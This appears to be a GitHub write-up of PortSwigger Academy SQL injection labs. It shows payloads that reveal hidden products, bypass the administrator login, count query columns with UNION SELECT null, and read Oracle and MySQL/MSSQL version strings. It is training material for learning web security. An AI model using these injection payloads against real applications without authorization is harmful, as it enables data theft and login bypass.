# LAB - 1  
## SQL injection vulnerability in WHERE clause allowing retrieval of hidden data

  - To solve the lab, performing an **SQL injection attack** that causes the application to display one or more unreleased products.

**(a)** Tech Gifts Page :

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/ac4bde7f-6754-41c9-8702-db68b2fd7a66)

**(b)** Add to the URL : 

  - `+OR+1=1--` 

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/576adc13-7138-4f98-86e7-ed833ac07a8b)

***


# LAB - 2 
## SQL injection vulnerability allowing login bypass

  - To solve the lab, performing an **SQL injection attack** that logs in to the application as the `administrator` user.

**(a)** Log-IN :
  - UserName : `administrator`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/cdd5aa56-04d9-4c16-8feb-bd7976e9596c)

**(b)** Logs in to the application as the `administrator` user.

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/99d37517-a17a-42bb-aa1c-42242a0b3caa)

***


# LAB - 3 
## SQL injection attack, querying the database type and version on Oracle

- Using a UNION attack to retrieve the results from an injected query.

- To solve the lab, displaying the database version string.

**(a)** First we check the number of columns by injecting null values with dual for oracle database.

  - `category=Tech Gifts'+union+select+null,null+from+dual--`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/39338334-ffb9-4a5b-923c-10bfdcec7587)

**(b)** Then we give `SELECT * FROM v$version` to retreive the Oracle database info

  - `category=Tech Gifts'+union+select+null,banner+from+v$version--`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/1e9ec5f6-333c-410b-a1c6-56f2139b1b43)

- Trying for Another Category

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/494d7050-eec0-4d58-945c-002f270f78af)

***
# LAB - 4 
## SQL injection attack, querying the database type and version on MySQL and Microsoft

- Using a UNION attack to retrieve the results from an injected query.

- To solve the lab, displaying the database version string.

**(a)** First we have to check the number of columns and string match :

  - `category=Lifestyle+union+select+null,'a'--`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/0ff5ebb8-ec39-4d57-b2f2-0c7425c031f8)

**(b)** Then we give `select @@version` for MySQL and Microsoft version and `%23` for `#` to comment out.

  - category=Lifestyle'+union+select+null,@@version%23

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/73e00447-0bca-4be4-a607-7f222b5087a7)


# LAB - 7 
## SQL injection UNION attack, determining the number of columns returned by the query

- About

  - This lab contains a [SQL injection](https://portswigger.net/web-security/sql-injection) vulnerability in the product category filter. 
  - Using a UNION attack to retrieve the results from an injected query.
  - To solve the lab, displaying the database version string.

- The first step of such an attack is to determine the number of columns that are being returned by the query. 

- To solve the lab, We are determining the number of columns returned by the query by performing a SQL injection UNION attack that returns an additional row containing null values.

**(a)** Category - PETS :

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/85dbabec-a84c-418b-9315-f6aa2a9baaa0)

**(b)** Using one and two null values will gives us Internal Server Error due to non-matching of null values with number of columns.
  - `category='Pets'+union+select+null,null,.....<No of null occurences> --`
  - `category=Pets+union+select+null--`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/97d1e483-027f-4961-87b8-8561c85a6adc)

**(c)** Using third null will match the number of columns : 
  - `category=Pets+union+select+null,null,null--`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/1e8ec85a-3832-4355-bc21-1600d33840a9)
